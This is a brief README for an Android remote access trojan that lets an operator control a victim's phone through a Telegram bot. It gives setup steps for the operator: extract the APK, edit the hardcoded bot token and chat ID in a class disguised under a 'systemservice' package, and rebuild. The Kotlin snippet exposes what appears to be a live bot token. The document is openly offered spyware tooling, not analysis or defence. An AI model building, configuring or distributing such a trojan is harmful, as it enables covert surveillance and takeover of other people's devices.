# Phone-controller-remote-access-trojan
remote access trojan or full mobile app control through telegram bot 
download apk and use mt manager And extract apk change File: app/src/main/kotlin/com/svc/systemservice/MonitorService.kt
Lines: inside the companion object at the top of the class (~line 16–18)

kotlin
companion object {
    const val CHANNEL_ID = "svc"
    const val NOTIF_ID = 1
    const val TOKEN = "9128337596:AAFXSqvbTgwbuu1szrz7zwc7JdmbqqWjaQI"
    const val CHAT_ID = "7515975341"
    @Volatile var alive = false
}
Change those two lines:

TOKEN → new bot token from BotFather

CHAT_ID → new chat id

No other file holds them — BotClient and CommandHandler receive them via constructor from MonitorService, so nothing else to touch.

After editing:

Save the file.

Build → Build APK.

